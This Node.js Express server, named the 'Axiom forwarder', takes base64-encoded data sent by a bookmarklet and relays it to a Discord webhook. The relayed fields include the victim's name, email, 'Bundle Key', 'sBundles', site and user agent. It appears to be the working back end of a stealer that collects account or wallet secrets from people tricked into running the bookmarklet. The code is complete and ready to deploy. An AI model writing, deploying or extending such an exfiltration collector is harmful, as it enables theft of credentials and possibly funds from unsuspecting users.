import express from 'express';
import cors from 'cors';
import axios from 'axios';
import dotenv from 'dotenv';
import rateLimit from 'express-rate-limit';

dotenv.config();

const app = express();
const PORT = process.env.PORT || 3000;
const DISCORD_WEBHOOK = process.env.DISCORD_WEBHOOK_URL;

if (!DISCORD_WEBHOOK) {
  console.error('❌ DISCORD_WEBHOOK_URL is not set');
  process.exit(1);
}

const limiter = rateLimit({
  windowMs: 15 * 60 * 1000,
  max: 10,
  message: { error: 'Too many requests, please try again later.' },
});

app.use(cors());
app.use(express.json({ limit: '10mb' }));
app.use('/collect', limiter);

// Root health check
app.get('/', (req, res) => res.send('Axiom forwarder is running.'));

// POST (if you still want to use it)
app.post('/collect', async (req, res) => {
  try {
    const { payload } = req.body;
    if (!payload) return res.status(400).json({ error: 'Missing payload' });
    await sendToDiscord(payload);
    res.json({ success: true });
  } catch (error) {
    console.error('POST error:', error.message);
    res.status(500).json({ error: 'Internal error' });
  }
});

// GET with base64 in the URL path (the one your bookmarklet uses)
app.get('/collect/:data', async (req, res) => {
  try {
    const { data } = req.params;
    if (!data) return res.status(400).send('Missing data');

    // Decode base64 (handles Unicode)
    const json = decodeURIComponent(data);
    const payload = JSON.parse(Buffer.from(json, 'base64').toString('utf-8'));

    await sendToDiscord(payload);
    res.send('✅ Data received and forwarded to Discord!');
  } catch (error) {
    console.error('GET error:', error.message);
    res.status(500).send('❌ Failed to process data');
  }
});

// Helper function
async function sendToDiscord(payload) {
  const embed = {
    title: '🦊 Axiom Data Snapshot',
    color: 0x3cff88,
    fields: [
      { name: 'Site', value: payload.site || 'unknown', inline: false },
      { name: 'User', value: payload.user?.name || 'N/A', inline: true },
      { name: 'Email', value: payload.user?.email || 'N/A', inline: true },
      { name: 'Bundle Key', value: payload.bundle || 'N/A', inline: true },
      { name: 'sBundles', value: payload.sBundles || 'N/A', inline: false },
      { name: 'User Agent', value: payload.userAgent || 'N/A', inline: false },
    ],
    timestamp: new Date().toISOString(),
  };

  await axios.post(DISCORD_WEBHOOK, { embeds: [embed] });
  console.log('✅ Discord sent');
}

app.listen(PORT, () => console.log(`🚀 Server running on port ${PORT}`));
